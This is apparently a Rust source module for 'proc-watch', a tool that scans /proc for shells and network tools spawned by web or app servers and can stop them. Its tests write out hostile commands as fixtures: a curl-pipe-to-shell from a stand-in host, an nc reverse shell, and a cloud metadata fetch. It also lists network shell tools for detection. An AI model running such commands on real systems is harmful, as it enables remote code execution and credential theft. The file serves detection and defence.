//! Web & application child-process guard (`proc-watch`).
//!
//! Autonomous attack agents (such as ARTEX) frequently chain RCE or web-shell
//! uploads to make a web server or app runtime spawn `sh`, `bash`, `curl`,
//! `wget`, `nc`, or scripting interpreters. `proc-watch` inspects `/proc`
//! (either once or live with `--follow`) and flags suspicious child processes
//! whose parent is a web server or application runtime. With `--enforce`, it
//! freezes (`SIGSTOP`) or kills (`SIGKILL`) the offending child PID via
//! `enforce::signal_pids`.

use std::collections::{HashMap, HashSet};
use std::fs;
use std::path::Path;
use std::thread::sleep;
use std::time::Duration;

use anyhow::Result;
use serde::Serialize;

use crate::{enforce, notify};

pub const DEFAULT_PARENTS: &[&str] = &[
    "nginx", "apache2", "httpd", "caddy", "haproxy", "php-fpm", "gunicorn", "uvicorn", "uwsgi",
    "node", "deno", "bun", "java", "tomcat", "puma", "axum", "actix", "ast",
];

pub const SUSPICIOUS_CHILDREN: &[&str] = &[
    "sh",
    "bash",
    "dash",
    "zsh",
    "ash",
    "ksh",
    "busybox",
    "curl",
    "wget",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "python",
    "python2",
    "python3",
    "perl",
    "ruby",
    "php",
    "pwsh",
    "powershell",
];

#[derive(Serialize, Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub pid: u32,
    pub ppid: u32,
    pub parent_name: String,
    pub child_name: String,
    pub cmdline: String,
}

#[derive(Debug, Clone)]
pub struct Rules {
    pub parents: Vec<String>,
    pub allow_cmds: Vec<String>,
}

impl Rules {
    pub fn new(extra_parents: Vec<String>, allow_cmds: Vec<String>) -> Self {
        let mut parents: Vec<String> = DEFAULT_PARENTS.iter().map(|s| s.to_string()).collect();
        for p in extra_parents {
            let p = p.trim().to_ascii_lowercase();
            if !p.is_empty() && !parents.contains(&p) {
                parents.push(p);
            }
        }
        let allow_cmds = allow_cmds
            .into_iter()
            .map(|s| s.trim().to_ascii_lowercase())
            .filter(|s| !s.is_empty())
            .collect();
        Self {
            parents,
            allow_cmds,
        }
    }
}

fn parse_stat(stat: &str) -> Option<(String, u32)> {
    let open = stat.find('(')?;
    let close = stat.rfind(')')?;
    if close <= open {
        return None;
    }
    let comm = stat[open + 1..close].to_string();
    let after = &stat[close + 1..];
    // Fields after ')': state(0) ppid(1) ...
    let ppid = after.split_whitespace().nth(1)?.parse::<u32>().ok()?;
    Some((comm, ppid))
}

fn norm_bin_name(raw: &str) -> String {
    let base = raw.rsplit('/').next().unwrap_or(raw).to_ascii_lowercase();
    let base = base.trim_end_matches(" (deleted)");
    // Strip trailing version suffixes like python3.12 -> python3, php-fpm8.3 -> php-fpm
    let mut trimmed = base.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    if trimmed.is_empty() {
        trimmed = base;
    }
    // Preserve python2/python3/apache2 when explicitly listed
    if base.starts_with("python3") {
        "python3".to_string()
    } else if base.starts_with("python2") {
        "python2".to_string()
    } else if base.starts_with("apache2") {
        "apache2".to_string()
    } else {
        trimmed.to_string()
    }
}

fn read_cmdline(proc_dir: &Path, fallback_comm: &str) -> (String, String) {
    if let Ok(raw) = fs::read(proc_dir.join("cmdline")) {
        let argv: Vec<String> = raw
            .split(|b| *b == 0)
            .filter(|a| !a.is_empty())
            .map(|a| String::from_utf8_lossy(a).into_owned())
            .collect();
        if let Some(first) = argv.first() {
            let cmd = argv.join(" ");
            return (norm_bin_name(first), cmd);
        }
    }
    (norm_bin_name(fallback_comm), fallback_comm.to_string())
}

fn truncate_cmd(cmd: &str) -> String {
    if cmd.chars().count() > 160 {
        format!("{}…", cmd.chars().take(159).collect::<String>())
    } else {
        cmd.to_string()
    }
}

/// Scans `proc_root` (normally `/proc`) and returns suspicious child
/// processes spawned by monitored web/app parents, sorted by PID.
pub fn scan(proc_root: &Path, rules: &Rules) -> Vec<Finding> {
    let Ok(entries) = fs::read_dir(proc_root) else {
        return Vec::new();
    };
    let me = std::process::id();
    let mut procs: HashMap<u32, (u32, String, String, String)> = HashMap::new();

    for e in entries.flatten() {
        let Some(pid) = e.file_name().to_str().and_then(|s| s.parse::<u32>().ok()) else {
            continue;
        };
        if pid <= 1 {
            continue;
        }
        let p = e.path();
        let Ok(stat) = fs::read_to_string(p.join("stat")) else {
            continue;
        };
        let Some((comm, ppid)) = parse_stat(&stat) else {
            continue;
        };
        let (bin, cmdline) = read_cmdline(&p, &comm);
        let exe_name = fs::read_link(p.join("exe"))
            .ok()
            .map(|x| norm_bin_name(&x.display().to_string()))
            .unwrap_or_else(|| norm_bin_name(&comm));
        procs.insert(pid, (ppid, exe_name, bin, cmdline));
    }

    let my_parent = procs.get(&me).map(|v| v.0);
    let mut findings = Vec::new();

    for (&pid, (ppid, _exe, child_bin, cmdline)) in &procs {
        if pid == me || Some(pid) == my_parent {
            continue;
        }
        if !SUSPICIOUS_CHILDREN.contains(&child_bin.as_str()) {
            continue;
        }
        let Some((_, parent_exe, parent_bin, _)) = procs.get(ppid) else {
            continue;
        };
        let parent_match = rules
            .parents
            .iter()
            .any(|p| p == parent_exe || p == parent_bin);
        if !parent_match {
            continue;
        }
        let cmd_lower = cmdline.to_ascii_lowercase();
        if rules.allow_cmds.iter().any(|a| cmd_lower.contains(a)) {
            continue;
        }
        findings.push(Finding {
            pid,
            ppid: *ppid,
            parent_name: parent_exe.clone(),
            child_name: child_bin.clone(),
            cmdline: truncate_cmd(cmdline),
        });
    }

    findings.sort_by_key(|f| f.pid);
    findings
}

/// Evaluates one step of `proc-watch` (shared by `run` and `follow`).
#[allow(clippy::too_many_arguments)]
pub fn step(
    proc_root: &Path,
    rules: &Rules,
    seen: &mut HashSet<u32>,
    json: bool,
    signal: enforce::Signal,
    opts: &enforce::Opts,
    webhook: Option<&str>,
    runner: &mut dyn enforce::Runner,
) -> Result<Vec<Finding>> {
    let all = scan(proc_root, rules);
    let live_pids: HashSet<u32> = all.iter().map(|f| f.pid).collect();
    seen.retain(|p| live_pids.contains(p));

    let fresh: Vec<Finding> = all.into_iter().filter(|f| seen.insert(f.pid)).collect();
    if fresh.is_empty() {
        return Ok(fresh);
    }

    if json {
        println!("{}", serde_json::to_string(&fresh)?);
    } else {
        for f in &fresh {
            eprintln!(
                "CRITICAL  pid={} ppid={} ({} -> {}): {}",
                f.pid, f.ppid, f.parent_name, f.child_name, f.cmdline
            );
        }
    }

    for f in &fresh {
        let reason = format!(
            "{} (ppid {}) spawned {}: {}",
            f.parent_name, f.ppid, f.child_name, f.cmdline
        );
        notify::send(
            webhook,
            "proc-watch",
            "critical",
            &format!("pid:{}", f.pid),
            &reason,
            opts.enforce,
            opts.dry_run,
        );
    }

    if opts.enforce {
        let targets: Vec<enforce::PidTarget> = fresh
            .iter()
            .map(|f| {
                let (starttime, comm) = enforce::read_proc_identity(proc_root, f.pid)
                    .map(|(st, c)| (st, Some(c)))
                    .unwrap_or((None, Some(f.child_name.clone())));
                enforce::PidTarget {
                    pid: f.pid,
                    starttime,
                    comm,
                    reason: format!(
                        "{} (ppid {}) spawned {}: {}",
                        f.parent_name, f.ppid, f.child_name, f.cmdline
                    ),
                }
            })
            .collect();
        enforce::signal_pid_targets(proc_root, &targets, signal, opts, runner)?;
    }

    Ok(fresh)
}

pub fn run(
    rules: &Rules,
    json: bool,
    signal: enforce::Signal,
    opts: &enforce::Opts,
    webhook: Option<&str>,
) -> Result<u8> {
    if let Some(u) = webhook {
        notify::validate(u)?;
    }
    let mut seen = HashSet::new();
    let found = step(
        Path::new("/proc"),
        rules,
        &mut seen,
        json,
        signal,
        opts,
        webhook,
        &mut enforce::System,
    )?;
    if found.is_empty() && !json {
        println!("no suspicious child process spawned by web/app parents");
    }
    if !found.is_empty() && !opts.enforce && !json {
        println!(
            "\nTo freeze suspicious child processes: rerun with --enforce (try --dry-run first)."
        );
    }
    Ok(u8::from(!found.is_empty()))
}

pub fn follow(
    rules: &Rules,
    interval: Duration,
    json: bool,
    signal: enforce::Signal,
    opts: &enforce::Opts,
    webhook: Option<&str>,
) -> Result<u8> {
    if let Some(u) = webhook {
        notify::validate(u)?;
    }
    if opts.enforce {
        enforce::preflight(opts)?;
    }
    let mut seen = HashSet::new();
    eprintln!(
        "watching /proc every {}ms for suspicious child processes (Ctrl-C to stop)",
        interval.as_millis()
    );
    loop {
        step(
            Path::new("/proc"),
            rules,
            &mut seen,
            json,
            signal,
            opts,
            webhook,
            &mut enforce::System,
        )?;
        sleep(interval);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_proc(root: &Path, pid: u32, ppid: u32, comm: &str, cmdline: &[&str], exe: Option<&str>) {
        let p = root.join(pid.to_string());
        fs::create_dir_all(&p).unwrap();
        fs::write(p.join("stat"), format!("{pid} ({comm}) S {ppid} 1 1\n")).unwrap();
        let mut raw = Vec::new();
        for a in cmdline {
            raw.extend_from_slice(a.as_bytes());
            raw.push(0);
        }
        fs::write(p.join("cmdline"), raw).unwrap();
        #[cfg(unix)]
        if let Some(target) = exe {
            std::os::unix::fs::symlink(target, p.join("exe")).unwrap();
        }
        #[cfg(not(unix))]
        let _ = exe;
    }

    #[test]
    fn catches_web_parent_spawning_shell_or_downloader_and_ignores_normal_shells() {
        let dir = tempfile::tempdir().unwrap();
        let proc = dir.path();

        // Normal sshd -> bash (must NOT trigger)
        mk_proc(
            proc,
            100,
            1,
            "sshd",
            &["/usr/sbin/sshd"],
            Some("/usr/sbin/sshd"),
        );
        mk_proc(proc, 101, 100, "bash", &["-bash"], Some("/bin/bash"));

        // Web server nginx -> sh -c "curl http://evil/x | sh" (MUST trigger)
        mk_proc(
            proc,
            200,
            1,
            "nginx",
            &["nginx: worker"],
            Some("/usr/sbin/nginx"),
        );
        mk_proc(
            proc,
            201,
            200,
            "sh",
            &["/bin/sh", "-c", "curl -s http://evil.example/p | sh"],
            Some("/bin/dash"),
        );

        // App server node -> curl (MUST trigger)
        mk_proc(
            proc,
            300,
            1,
            "node",
            &["node", "server.js"],
            Some("/usr/bin/node"),
        );
        mk_proc(
            proc,
            301,
            300,
            "curl",
            &["curl", "http://169.254.169.254/latest/meta-data/"],
            Some("/usr/bin/curl"),
        );

        // Node spawning another node worker (must NOT trigger)
        mk_proc(
            proc,
            302,
            300,
            "node",
            &["node", "worker.js"],
            Some("/usr/bin/node"),
        );

        let rules = Rules::new(vec![], vec![]);
        let found = scan(proc, &rules);
        assert_eq!(found.len(), 2);
        assert_eq!(found[0].pid, 201);
        assert_eq!(found[0].parent_name, "nginx");
        assert_eq!(found[0].child_name, "sh");
        assert_eq!(found[1].pid, 301);
        assert_eq!(found[1].parent_name, "node");
        assert_eq!(found[1].child_name, "curl");
    }

    #[test]
    fn allow_cmd_and_step_enforces_once_per_pid() {
        let dir = tempfile::tempdir().unwrap();
        let proc = dir.path().join("proc");
        fs::create_dir_all(&proc).unwrap();
        mk_proc(
            &proc,
            200,
            1,
            "axum",
            &["./ast"],
            Some("/usr/local/bin/ast"),
        );
        mk_proc(
            &proc,
            201,
            200,
            "sh",
            &["/bin/sh", "-c", "/usr/local/bin/healthcheck.sh"],
            Some("/bin/sh"),
        );
        mk_proc(
            &proc,
            202,
            200,
            "bash",
            &["bash", "-c", "nc 198.51.100.9 4444 -e /bin/sh"],
            Some("/bin/bash"),
        );

        let rules = Rules::new(vec![], vec!["healthcheck.sh".into()]);
        let mut seen = HashSet::new();

        #[derive(Default)]
        struct FakeRunner(Vec<String>);
        impl enforce::Runner for FakeRunner {
            fn run(&mut self, argv: &[String]) -> Result<String> {
                self.0.push(argv.join(" "));
                Ok(String::new())
            }
        }

        let opts = enforce::Opts {
            enforce: true,
            dry_run: false,
            allow: vec![],
            audit_log: dir.path().join("audit.jsonl"),
        };
        let mut runner = FakeRunner::default();
        let f1 = step(
            &proc,
            &rules,
            &mut seen,
            false,
            enforce::Signal::Stop,
            &opts,
            None,
            &mut runner,
        )
        .unwrap();
        assert_eq!(f1.len(), 1);
        assert_eq!(f1[0].pid, 202);
        assert_eq!(runner.0, vec!["kill -STOP 202"]);

        // Second step sees same PID: must not re-signal
        let f2 = step(
            &proc,
            &rules,
            &mut seen,
            false,
            enforce::Signal::Stop,
            &opts,
            None,
            &mut runner,
        )
        .unwrap();
        assert!(f2.is_empty());
        assert_eq!(runner.0.len(), 1);
    }
}
